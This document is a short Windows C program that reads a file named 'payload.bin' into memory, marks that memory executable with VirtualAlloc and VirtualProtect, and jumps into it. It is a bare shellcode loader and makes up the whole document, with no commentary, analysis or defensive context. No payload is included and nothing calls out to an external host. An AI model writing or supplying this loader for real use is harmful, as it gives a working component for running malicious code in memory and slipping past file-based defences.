#include <windows.h>
#include <stdio.h>

int main()
{
    FILE *f = fopen("payload.bin", "rb");
    if (!f)
        return 1;
    fseek(f, 0, SEEK_END);
    long size = ftell(f);
    rewind(f);
    unsigned char *buf = (unsigned char *)malloc(size);
    fread(buf, 1, size, f);
    fclose(f);

    void *mem = VirtualAlloc(0, size, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    memcpy(mem, buf, size);
    DWORD old;
    VirtualProtect(mem, size, PAGE_EXECUTE_READ, &old);
    ((void (*)())mem)();
    return 0;
}